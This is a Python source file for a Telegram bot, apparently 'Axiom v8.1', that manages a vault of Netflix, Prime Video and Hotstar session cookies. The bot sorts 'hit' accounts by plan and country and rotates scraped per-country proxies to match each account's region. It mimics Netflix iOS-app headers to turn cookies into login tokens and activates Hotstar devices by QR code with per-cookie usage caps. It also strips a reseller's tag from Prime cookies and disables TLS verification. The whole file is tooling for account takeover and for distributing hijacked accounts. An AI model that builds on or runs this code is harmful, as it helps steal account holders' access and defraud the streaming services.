#!/usr/bin/env python3
# main.py — Axiom dual-vault bot v8.1: Prime/NF/JHS Hit Folders + Max-VPS + Country-Proxies
# v8.1 CHANGES (over v8.0):
#   • Crunchyroll (CR) code completely removed per user request (paths, checkers, /crtv, /crchecker, /crcookie)
#   • /nftoken fix: no longer picks Free-plan accounts — Free plan removed from vault completely
#   • NF Browse Hits now browses by COUNTRY (same as AMZN), not by plan
#   • Free plan subdir is no longer created (NFLX_PLAN_DIRS['free'] removed)
#   • Existing 'Netflix Cookies Hit/Free/' is skipped in /nftoken and meta-rebuild
# v8.0 carried-forward features:
#   • Country-aware proxy pool (proxyscraper country API) — kept for JHS use
#   • .rar fix: subprocess fallback (unrar / bsdtar / 7z) when rarfile lib can't find tool
#   • NFToken expiry: ms-epoch → human-readable datetime
#   • NFToken button on NF account detail page (/nf from selection)
#   • Threads max-VPS: workers = min(cpu*16, mem_mb//20, 800)
#   • Update pool = cpu*8 for instant dispatch on 16-core VPS
# Python 3.14-ready. Earliest supported: 3.10.

import os, re, sys, json, time, shutil, socket, random, signal, logging, hashlib, threading
import subprocess, importlib, warnings, zipfile, ssl, base64, io
import urllib.request, urllib.error, urllib.parse
import html as html_mod
import unicodedata
from pathlib import Path
from dataclasses import dataclass
from collections import Counter, deque
from datetime import datetime, timedelta, timezone
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, FIRST_COMPLETED

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

try:
    import cloudscraper
    HAS_CLOUDSCRAPER = True
except ImportError:
    HAS_CLOUDSCRAPER = False

try:
    from pyzbar.pyzbar import decode as _pyzbar_decode
    from PIL import Image
    _HAS_PYZBAR = True
except Exception:
    _HAS_PYZBAR = False

try:
    import rarfile
    _HAS_RARFILE = True
except ImportError:
    _HAS_RARFILE = False

import uuid as _uuid

assert sys.version_info >= (3, 10), f"need py>=3.10, got {sys.version_info}"

warnings.filterwarnings("ignore")
logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("axiom")
for noisy in ("httpx", "httpcore", "urllib3"):
    logging.getLogger(noisy).setLevel(logging.WARNING)

_shutdown = False
def _sigterm(_sig, _frm):
    global _shutdown; _shutdown = True
    log.info("SIGTERM — graceful shutdown")
try: signal.signal(signal.SIGTERM, _sigterm)
except Exception: pass


# ===========================================================================
# v8.0: VPS auto-adoption — MAXIMUM threads, 100% CPU/MEM usage
# ===========================================================================
def _auto_detect_workers() -> int:
    cpu = os.cpu_count() or 4
    mem_mb = 4096
    try:
        with open("/proc/meminfo") as f:
            kv = dict(re.findall(r"(\w+):\s+(\d+)", f.read()))
        avail_kb = int(kv.get("MemAvailable", kv.get("MemFree", 0)))
        mem_mb = avail_kb // 1024
    except Exception:
        pass
    # v8.0: 16 threads per core (I/O-bound checker work, low memory per thread)
    by_mem = mem_mb // 20        # 20MB per worker (was 25 → more aggressive)
    by_cpu = cpu * 16           # 16 threads per core (was 12)
    workers = min(by_cpu, by_mem, 800)
    if workers < 32: workers = 32
    log.info(f"v8.0 vps max-adopt: cpu={cpu} cores, mem={mem_mb}MB avail -> workers={workers} (cpu_cap={by_cpu}, mem_cap={by_mem})")
    return workers


# ===========================================================================
# httpx bootstrap
# ===========================================================================
def _try_install_httpx() -> bool:
    for flags in ([], ["--break-system-packages"], ["--user"],
                  ["--break-system-packages", "--user"]):
        try:
            if subprocess.run(
                [sys.executable, "-m", "pip", "install", "--quiet",
                 "--disable-pip-version-check", "httpx[http2]", *flags],
                capture_output=True, timeout=180).returncode == 0:
                return True
        except Exception: continue
    return False

try:
    import httpx; HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = _try_install_httpx()
    if HAS_HTTPX:
        importlib.invalidate_caches()
        try: import httpx
        except ImportError: HAS_HTTPX = False; httpx = None
    else: httpx = None

log.info(f"transport: {'httpx' if HAS_HTTPX else 'stdlib'}")

_SSL_CTX = ssl.create_default_context()
_SSL_CTX.check_hostname = False; _SSL_CTX.verify_mode = ssl.CERT_NONE

_HTTPX_CLIENT = None
if HAS_HTTPX and httpx is not None:
    try:
        try:
            _HTTPX_CLIENT = httpx.Client(verify=False, http2=True,
                timeout=httpx.Timeout(6.0, connect=3.0, read=6.0),
                limits=httpx.Limits(max_connections=300, max_keepalive_connections=150),
                follow_redirects=False)
        except Exception:
            _HTTPX_CLIENT = httpx.Client(verify=False,
                timeout=httpx.Timeout(6.0, connect=3.0, read=6.0),
                limits=httpx.Limits(max_connections=300, max_keepalive_connections=150),
                follow_redirects=False)
    except Exception as e:
        log.warning(f"httpx init: {e}"); _HTTPX_CLIENT = None


# ===========================================================================
# HTTP core
# ===========================================================================
class CIHeaders:
    __slots__ = ("_d",)
    def __init__(self, items=None):
        self._d = {}
        if items:
            try:
                for k, v in items: self._d[k.lower()] = v
            except Exception: pass
    def get(self, k, d=None): return self._d.get(k.lower(), d)
    def __getitem__(self, k): return self._d[k.lower()]
    def __contains__(self, k): return k.lower() in self._d
    def items(self): return self._d.items()

class Resp:
    __slots__ = ("status_code", "headers", "content", "text", "url", "new_cookies")
    def __init__(self, s, h, c, u, nc=None):
        self.status_code = s; self.headers = h; self.content = c
        self.text = c.decode("utf-8", "replace") if c else ""
        self.url = u; self.new_cookies = nc or {}
    def json(self): return json.loads(self.text)

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None

def _do_http(method, url, *, headers=None, data=None,
             allow_redirects=False, timeout=5, proxy=None):
    hdrs = dict(headers or {})
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data).encode()
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        elif isinstance(data, str): body = data.encode()
        else: body = data

    if _HTTPX_CLIENT is not None and httpx is not None:
        try:
            kw = {"follow_redirects": allow_redirects}
            if proxy and not proxy.startswith("socks"): kw["proxy"] = proxy
            r = _HTTPX_CLIENT.request(method, url, headers=hdrs, content=body, timeout=timeout, **kw)
            nc = {}
            try:
                for k, v in r.cookies.items(): nc[k] = v
            except Exception: pass
            return Resp(r.status_code, CIHeaders(r.headers.items()), r.content, str(r.url), nc)
        except Exception as e:
            log.debug(f"httpx->stdlib: {e}")

    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    hs = [urllib.request.HTTPSHandler(context=_SSL_CTX)]
    if not allow_redirects: hs.append(_NoRedirect())
    if proxy and not proxy.startswith("socks"):
        hs.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    opener = urllib.request.build_opener(*hs)
    nc = {}
    try:
        with opener.open(req, timeout=timeout) as r:
            content = r.read()
            try: scs = r.headers.get_all("Set-Cookie") or []
            except Exception:
                sc = r.headers.get("Set-Cookie"); scs = [sc] if sc else []
            for sc in scs:
                first = sc.split(";", 1)[0].strip()
                if "=" in first:
                    k, v = first.split("=", 1); nc[k.strip()] = v.strip()
            return Resp(r.status if hasattr(r, "status") else r.getcode(),
                        CIHeaders(r.headers.items()), content,
                        r.geturl() if hasattr(r, "geturl") else url, nc)
    except urllib.error.HTTPError as e:
        return Resp(e.code, CIHeaders(e.headers.items() if e.headers else []),
                    e.read() if e.fp else b"",
                    e.geturl() if hasattr(e, "geturl") else url, nc)


def _stream_to_file(url, dest: Path, timeout=60) -> int:
    dest.parent.mkdir(parents=True, exist_ok=True)
    total = 0
    if _HTTPX_CLIENT is not None and httpx is not None:
        try:
            with _HTTPX_CLIENT.stream("GET", url, timeout=timeout) as r:
                r.raise_for_status()
                with open(dest, "wb") as f:
                    for ch in r.iter_bytes(chunk_size=2_097_152):
                        f.write(ch); total += len(ch)
            return total
        except Exception: pass
    req = urllib.request.Request(url)
    with urllib.request.build_opener(urllib.request.HTTPSHandler(context=_SSL_CTX)).open(req, timeout=timeout) as r:
        with open(dest, "wb") as f:
            while True:
                ch = r.read(2_097_152)
                if not ch: break
                f.write(ch); total += len(ch)
    return total


def _fetch_tg_file_bytes(file_id: str, timeout=30):
    info = tg("getFile", file_id=file_id, timeout=8)
    if not info.get("ok"):
        return None
    remote = info["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{remote}"
    if _HTTPX_CLIENT is not None and httpx is not None:
        try:
            r = _HTTPX_CLIENT.get(url, timeout=timeout)
            if r.status_code == 200:
                return r.content
        except Exception:
            pass
    req = urllib.request.Request(url)
    try:
        with urllib.request.build_opener(urllib.request.HTTPSHandler(context=_SSL_CTX)).open(req, timeout=timeout) as r:
            return r.read()
    except Exception:
        return None


def tg_send_document(chat_id, file_path: Path, caption=None, reply_to=None,
                     timeout=120, filename=None):
    if not BOT_TOKEN:
        return {"ok": False, "error": "no token"}
    if not file_path.exists():
        return {"ok": False, "error": "file not found"}
    boundary = f"----axiom{_uuid.uuid4().hex}"
    fields = {"chat_id": str(chat_id)}
    if caption:
        fields["caption"] = caption[:1000]
    if reply_to:
        fields["reply_to_message_id"] = str(reply_to)
    parts = b""
    for k, v in fields.items():
        parts += (
            f"--{boundary}\r\n".encode()
            + f'Content-Disposition: form-data; name="{k}"\r\n\r\n'.encode()
            + v.encode() + b"\r\n"
        )
    fname = filename or file_path.name
    mime = "application/zip" if fname.endswith(".zip") else "text/plain"
    with open(file_path, "rb") as f:
        file_data = f.read()
    parts += (
        f"--{boundary}\r\n".encode()
        + f'Content-Disposition: form-data; name="document"; filename="{fname}"\r\n'.encode()
        + f"Content-Type: {mime}\r\n\r\n".encode()
        + file_data + b"\r\n"
        + f"--{boundary}--\r\n".encode()
    )
    headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    try:
        r = _do_http("POST", url, headers=headers, data=parts, timeout=timeout)
        if not r.text or not r.text.strip():
            return {"ok": False, "error": "empty response"}
        return r.json()
    except Exception as e:
        log.warning(f"tg_send_document: {e}")
        return {"ok": False, "error": str(e)}


class Session:
    def __init__(self, cookies=None): self.cookies = dict(cookies or {})
    def get_dict(self): return dict(self.cookies)
    def request(self, method, url, *, headers=None, data=None,
                allow_redirects=False, timeout=5, proxies=None):
        hdrs = dict(headers or {})
        if self.cookies and "Cookie" not in hdrs:
            hdrs["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        proxy = (proxies.get("https") or proxies.get("http")) if proxies else None
        r = _do_http(method, url, headers=hdrs, data=data,
                     allow_redirects=allow_redirects, timeout=timeout, proxy=proxy)
        for k, v in r.new_cookies.items(): self.cookies[k] = v
        return r
    def get(self, url, **kw): return self.request("GET", url, **kw)
    def post(self, url, **kw): return self.request("POST", url, **kw)


# ===========================================================================
# Config
# ===========================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
API_ID    = os.getenv("API_ID", "").strip()
API_HASH  = os.getenv("API_HASH", "").strip()

PRIVILEGED_IDS = {
    7354571852,
    6842531715,
}

def _parse_admin_ids():
    raw = os.getenv("ADMIN_IDS", "")
    return {int(x) for x in re.split(r"[,;\s]+", raw) if x.strip().lstrip("-").isdigit()}
ADMIN_IDS = _parse_admin_ids()

def is_privileged(user_id) -> bool:
    try: return int(user_id) in PRIVILEGED_IDS
    except Exception: return False

# v8.1: Hit folders — Prime/NF/JHS Hit folders (CR removed in v8.1)
VAULT_DIR  = Path("vault/cookie/amzn")
NFLX_DIR   = Path("vault/cookie/nflx")
JHS_DIR    = Path("vault/cookie/jhs")
HITS_DIR   = Path("hits")
HITS_META  = HITS_DIR / "_meta.json"
# v7.8: PrimeVideo hits = "Prime Cookies Hit/" (prime_checker.py output folder)
HITS_AMZN  = Path("Prime Cookies Hit")
# v7.8: Netflix hits = "Netflix Cookies Hit/" (nf_checker.py output folder)
HITS_NFLX  = Path("Netflix Cookies Hit")
HITS_JHS   = HITS_DIR / "jhs"
STATE_DIR  = Path(".state")
UPLOAD_DIR = Path("uploads")
EXPORT_DIR = Path("exports")
COOKIE_EXPORT_DIR = Path("cookie_exports")
PROXY_FILE = "proxy.txt"

NF_CHECKER_SCRIPT = Path("nf_checker.py")
PRIME_CHECKER_SCRIPT = Path("prime_checker.py")

# v8.1: NF plan subdirs — Free plan removed completely (no longer created)
NFLX_PLAN_DIRS = {
    "premium": HITS_NFLX / "Premium",
    "standard": HITS_NFLX / "Standard",
    "standard_with_ads": HITS_NFLX / "Standard_with_ads",
    "basic": HITS_NFLX / "Basic",
    "mobile": HITS_NFLX / "Mobile",
    "unknown": HITS_NFLX / "Unknown",
}
NFLX_PLAN_LABELS = {
    "premium": "Premium",
    "standard": "Standard",
    "standard_with_ads": "Standard with ads",
    "basic": "Basic",
    "mobile": "Mobile",
    "unknown": "Unknown",
}

PRIME_OUTPUT_DIR = HITS_AMZN  # v7.8: prime_checker.py outputs here

# v7.8: Instant response — shorter timeouts
TIMEOUT_ACK    = 2
TIMEOUT_VALID  = 6
TIMEOUT_ACT    = 10
CHECK_WORKERS  = 50
CACHE_TTL      = 300
PROMOTE_INTERVAL = 30 * 60
DET_CACHE_MAX  = 500
UPLOAD_ANALYZE_TIMEOUT = 480
ACCOUNTS_PER_PAGE = 20

# v7.8: Poll timeout shorter for instant response
POLL_TIMEOUT = 15  # was 30

_PROMOTE_LOCK = threading.Lock()
# v8.1: CR removed from promote running map
_PROMOTE_RUNNING = {"amzn": False, "nflx": False, "jhs": False}
_PROMOTE_STATE_LOCK = threading.Lock()

JHS_PROXY_HTTP_URL   = "https://api.proxyscraper.com/v1/http/in.txt"
JHS_PROXY_SOCKS5_URL = "https://api.proxyscraper.com/v1/socks5/in.txt"
JHS_PROXY_REFRESH    = 600
JHS_PROXY_TIMEOUT    = 12
JHS_CHECK_RETRIES    = 3
JHS_ACTIVATE_RETRIES = 2

# v8.0: Country-aware proxy pool (proxyscraper country API)
# Format: https://api.proxyscraper.com/v1/http/<cc>.txt?max_latency=1000
# where <cc> is ISO 3166-1 alpha-2 lowercase (us, de, gb, in, ...)
COUNTRY_PROXY_HTTP_BASE   = "https://api.proxyscraper.com/v1/http"
COUNTRY_PROXY_SOCKS5_BASE = "https://api.proxyscraper.com/v1/socks5"
COUNTRY_PROXY_MAX_LATENCY = 1000
_country_proxies: dict[str, list[str]] = {}
_country_proxies_ts: dict[str, float] = {}
_country_proxies_lock = threading.Lock()
_country_proxy_idx: dict[str, int] = {}

_jhs_proxies: list[str] = []
_jhs_proxies_ts: float = 0.0
_jhs_proxies_lock = threading.Lock()
_jhs_proxy_idx = 0

JHS_SETTINGS_URL = "https://www.hotstar.com/api/internal/bff/v2/slugs/in/settings"
JHS_QR_SCAN_URL   = "https://api.qrserver.com/v1/read-qr-code/"
JHS_REQUIRED_COOKIES = ("sessionUserUP", "userUP")
JHS_OPTIONAL_COOKIES = ("deviceId", "userCountryCode", "userHID", "userPID")
JHS_ALL_COOKIE_NAMES = set(JHS_REQUIRED_COOKIES + JHS_OPTIONAL_COOKIES)
JHS_COOKIE_USAGE_LIMIT = 3
JHS_COOKIE_USAGE_FILE = STATE_DIR / "jhs_cookie_usage.json"

AMZ_CBL_URL       = "https://www.amazon.com/a/code"
NF_MEMBERSHIP_URL = "https://www.netflix.com/account/membership"
NF_TV2_URL        = "https://www.netflix.com/tv2"
NF_GRAPHQL_URL    = "https://www.netflix.com/graphql"
NF_TOKEN_URL      = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

PV_BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36")
NF_BROWSER_UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36")

DEF_HDRS = {"User-Agent": PV_BROWSER_UA, "Accept-Language": "en-US,en;q=0.9",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
NF_HDRS  = {"user-agent": NF_BROWSER_UA, "accept-language": "en-US,en;q=0.9",
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}

SESSION_KEYS = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")
NF_REQUIRED  = ("NetflixId",)
NF_OPTIONAL  = ("SecureNetflixId", "nfvdid", "OptanonConsent")
NF_ALL_NAMES = set(NF_REQUIRED + NF_OPTIONAL)
NF_CANONICAL = {n.lower(): n for n in NF_ALL_NAMES}

NFTOKEN_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-", "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US", "locale": "en-US",
    "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1", "odpAware": "true",
    "path": '["account","token","default"]', "pathFormat": "graph", "pixelDensity": "2.0",
    "progressive": "false", "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1", "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1", "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone", "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1", "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "", "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US", "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5", "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "", "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo", "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Ho_Chi_Minh",
}

STATS = {"logins": 0, "ok": 0, "fail": 0, "bad_code": 0,
         "checks": 0, "hits": 0, "promoted": 0, "dropped": 0,
         "prime_checks": 0, "prime_hits": 0,
         "upload_timeouts": 0,
         "jhs_qr_scans": 0, "jhs_activations": 0,
         "jhs_success": 0, "jhs_fail": 0, "jhs_cookies_deleted": 0,
         "jhs_proxy_refreshes": 0, "jhs_proxy_rotations": 0,
         "nftoken_gens": 0, "nftoken_ok": 0, "nftoken_fail": 0,
         "cookie_exports": 0, "single_cookie_exports": 0,
         "nfcheck_runs": 0, "nfcheck_hits": 0,
         "country_proxy_fetches": 0,
         "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

# v7.8: Larger update pool for instant response on 16-core VPS
_UPDATE_POOL = None  # created in main() after auto-detect
_CHECK_POOL  = None

_DET_CACHE: "deque[tuple]" = deque(maxlen=DET_CACHE_MAX)
_DET_CACHE_KEYS: "deque[object]" = deque(maxlen=DET_CACHE_MAX)
_DET_CACHE_LOCK = threading.Lock()

_META_LOCK = threading.Lock()
# v8.1: CR removed
_META: dict = {"amzn": [], "nflx": [], "jhs": []}

_USER_NAMES: dict[int, str] = {}

_PENDING_ACTIVATION: dict = {}
_PENDING_LOCK = threading.Lock()
_PENDING_TTL = 120

_PENDING_QR: dict = {}
_PENDING_QR_LOCK = threading.Lock()
_PENDING_QR_TTL = 180


# ===========================================================================
# JHS proxy pool
# ===========================================================================
def _fetch_jhs_proxies(force: bool = False):
    global _jhs_proxies, _jhs_proxies_ts, _jhs_proxy_idx
    if not force and _jhs_proxies and (time.time() - _jhs_proxies_ts < JHS_PROXY_REFRESH):
        return
    out = []
    for url in (JHS_PROXY_HTTP_URL, JHS_PROXY_SOCKS5_URL):
        try:
            r = _do_http("GET", url, timeout=15, allow_redirects=True)
            if r.status_code == 200 and r.text:
                for line in r.text.splitlines():
                    line = line.strip()
                    if not line or line.startswith("#"): continue
                    if url == JHS_PROXY_SOCKS5_URL:
                        out.append(f"socks5://{line}")
                    else:
                        out.append(f"http://{line}")
        except Exception as e:
            log.warning(f"jhs proxy fetch {url}: {e}")
    seen = set(); deduped = []
    for p in out:
        if p not in seen:
            seen.add(p); deduped.append(p)
    with _jhs_proxies_lock:
        _jhs_proxies = deduped
        _jhs_proxies_ts = time.time()
        _jhs_proxy_idx = 0
    STATS["jhs_proxy_refreshes"] += 1
    log.info(f"jhs proxies: fetched {len(deduped)} from proxyscraper")


def _jhs_get_next_proxy() -> str | None:
    global _jhs_proxy_idx
    if not _jhs_proxies or (time.time() - _jhs_proxies_ts > JHS_PROXY_REFRESH):
        _fetch_jhs_proxies()
    with _jhs_proxies_lock:
        if not _jhs_proxies: return None
        p = _jhs_proxies[_jhs_proxy_idx % len(_jhs_proxies)]
        _jhs_proxy_idx += 1
        return p

def _jhs_proxy_count() -> int:
    with _jhs_proxies_lock: return len(_jhs_proxies)

def _jhs_proxies_age() -> str:
    if not _jhs_proxies: return "empty"
    age = int(time.time() - _jhs_proxies_ts)
    if age < 60: return f"{age}s"
    return f"{age//60}m"


# ===========================================================================
# v8.0: Country-aware proxy pool — proxyscraper.com per-country
#   https://api.proxyscraper.com/v1/http/<cc>.txt?max_latency=1000
#   https://api.proxyscraper.com/v1/socks5/<cc>.txt?max_latency=1000
#   where <cc> is ISO 3166-1 alpha-2 lowercase (us, de, gb, in, jp, ...)
# ===========================================================================
def _normalize_cc(cc: str) -> str:
    """Return lowercase ISO 3166-1 alpha-2 country code (us, de, gb…)."""
    if not cc: return ""
    cc = str(cc).strip().lower()
    if not cc: return ""
    # allow either 2-letter codes or full english names (proxyscraper accepts 2-letter only)
    if len(cc) == 2 and cc.isalpha(): return cc
    # fallback map for common full names -> cc
    name_map = {
        "united states": "us", "usa": "us", "america": "us",
        "united kingdom": "gb", "uk": "gb", "britain": "gb",
        "germany": "de", "france": "fr", "spain": "es", "italy": "it",
        "turkey": "tr", "brazil": "br", "japan": "jp", "south korea": "kr",
        "korea": "kr", "india": "in", "canada": "ca", "australia": "au",
        "mexico": "mx", "netherlands": "nl", "sweden": "se", "norway": "no",
        "denmark": "dk", "finland": "fi", "poland": "pl", "russia": "ru",
        "argentina": "ar", "chile": "cl", "colombia": "co", "peru": "pe",
        "uae": "ae", "saudi arabia": "sa", "south africa": "za",
        "indonesia": "id", "malaysia": "my", "singapore": "sg",
        "thailand": "th", "vietnam": "vn", "philippines": "ph",
        "portugal": "pt", "romania": "ro", "hungary": "hu",
        "czech republic": "cz", "czechia": "cz", "ukraine": "ua",
        "austria": "at", "switzerland": "ch", "belgium": "be",
        "israel": "il", "taiwan": "tw", "hong kong": "hk",
        "pakistan": "pk", "new zealand": "nz", "ireland": "ie",
        "greece": "gr", "iceland": "is", "luxembourg": "lu",
        "slovakia": "sk", "slovenia": "si", "croatia": "hr",
        "serbia": "rs", "bulgaria": "bg", "lithuania": "lt",
        "latvia": "lv", "estonia": "ee",
    }
    return name_map.get(cc, "")


def _fetch_country_proxies(cc: str, force: bool = False) -> list:
    """Fetch HTTP + SOCKS5 proxies for a country code (us, de, gb…)."""
    cc = _normalize_cc(cc)
    if not cc: return []
    with _country_proxies_lock:
        cached = _country_proxies.get(cc, [])
        ts = _country_proxies_ts.get(cc, 0.0)
    if not force and cached and (time.time() - ts < JHS_PROXY_REFRESH):
        return cached
    out = []
    http_url  = f"{COUNTRY_PROXY_HTTP_BASE}/{cc}.txt?max_latency={COUNTRY_PROXY_MAX_LATENCY}"
    socks_url = f"{COUNTRY_PROXY_SOCKS5_BASE}/{cc}.txt?max_latency={COUNTRY_PROXY_MAX_LATENCY}"
    for url, scheme in ((http_url, "http"), (socks_url, "socks5")):
        try:
            r = _do_http("GET", url, timeout=15, allow_redirects=True)
            if r.status_code == 200 and r.text:
                for line in r.text.splitlines():
                    line = line.strip()
                    if not line or line.startswith("#"): continue
                    out.append(f"{scheme}://{line}")
        except Exception as e:
            log.warning(f"country proxy fetch {url}: {e}")
    seen = set(); deduped = []
    for p in out:
        if p not in seen:
            seen.add(p); deduped.append(p)
    with _country_proxies_lock:
        _country_proxies[cc] = deduped
        _country_proxies_ts[cc] = time.time()
        _country_proxy_idx[cc] = 0
    STATS["country_proxy_fetches"] += 1
    log.info(f"country proxies [{cc}]: fetched {len(deduped)} from proxyscraper")
    return deduped


def _country_get_next_proxy(cc: str) -> str | None:
    """Return next proxy URL for the given country (round-robin). Auto-fetches if stale."""
    cc = _normalize_cc(cc)
    if not cc: return _jhs_get_next_proxy()  # fallback to generic pool
    with _country_proxies_lock:
        cached = _country_proxies.get(cc, [])
        ts = _country_proxies_ts.get(cc, 0.0)
    if not cached or (time.time() - ts > JHS_PROXY_REFRESH):
        _fetch_country_proxies(cc)
    with _country_proxies_lock:
        proxies = _country_proxies.get(cc, [])
        if not proxies:
            return None
        idx = _country_proxy_idx.get(cc, 0)
        p = proxies[idx % len(proxies)]
        _country_proxy_idx[cc] = idx + 1
        return p


def _country_proxy_count(cc: str) -> int:
    cc = _normalize_cc(cc)
    if not cc: return _jhs_proxy_count()
    with _country_proxies_lock: return len(_country_proxies.get(cc, []))


def _country_proxies_age(cc: str) -> str:
    cc = _normalize_cc(cc)
    if not cc: return _jhs_proxies_age()
    with _country_proxies_lock:
        if not _country_proxies.get(cc): return "empty"
        age = int(time.time() - _country_proxies_ts.get(cc, 0.0))
    if age < 60: return f"{age}s"
    return f"{age//60}m"


# ===========================================================================
# Helpers
# ===========================================================================
def parse_proxy_line(line: str):
    line = line.strip()
    if not line or line.startswith("#"): return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    line = re.sub(r"\s+", " ", line).strip()
    m = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://"
        r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line, re.I)
    if m:
        d = m.groupdict(); h = d["host"].strip("[]")
        u = (f"{d['scheme']}://{d['user']}:{d['password']}@{h}:{d['port']}"
             if d.get("user") else f"{d['scheme']}://{h}:{d['port']}")
        return {"http": u, "https": u}
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        u = f"http://{m.group('host')}:{m.group('port')}"
        return {"http": u, "https": u}
    return None

def load_proxies():
    out = []
    if os.path.exists(PROXY_FILE):
        try:
            with open(PROXY_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    p = parse_proxy_line(line)
                    if p and not p["http"].startswith("socks"): out.append(p)
        except OSError: pass
    return out

def sanitize(n): return re.sub(r"[^\w\-. ]", "_", str(n)).strip() or "unknown"

def _unique_path(dir_: Path, stem: str, suffix: str) -> Path:
    dir_.mkdir(parents=True, exist_ok=True)
    base = sanitize(stem) or "cookie"
    p = dir_ / f"{base}{suffix}"
    if not p.exists(): return p
    for _ in range(50):
        p = dir_ / f"{base}_{random.randint(0, 0xFFFFF):05X}{suffix}"
        if not p.exists(): return p
    return p

def _acct_hash(fname: str) -> str:
    return hashlib.md5(fname.encode("utf-8", "ignore")).hexdigest()[:10]

def remember_user(u):
    if not u: return
    uid = u.get("id")
    if not uid: return
    name = u.get("username")
    display = f"@{name}" if name else (u.get("first_name") or f"user_{uid}")
    _USER_NAMES[uid] = display

def user_display(uid) -> str:
    return _USER_NAMES.get(uid, f"user_{uid}")


# ===========================================================================
# v7.8: Strip @Serzex_demon footer from Prime cookies + convert to Netscape
# ===========================================================================
SERZEX_FOOTER = "----@Serzex_demon"

def _clean_prime_cookie(raw: str) -> str:
    """v7.8: Remove ----@Serzex_demon❤️---- footer and convert to clean Netscape."""
    if not raw: return ""
    lines = raw.splitlines()
    cleaned = []
    for line in lines:
        line = line.rstrip()
        if SERZEX_FOOTER in line:
            continue  # skip the footer line
        if not line.strip():
            continue  # skip empty lines
        cleaned.append(line)
    # ensure it starts with Netscape header
    if cleaned and not cleaned[0].startswith("# Netscape"):
        cleaned.insert(0, "# Netscape HTTP Cookie File")
    return "\n".join(cleaned)


def _json_to_cookie_list(data):
    if data is None: return []
    if isinstance(data, str):
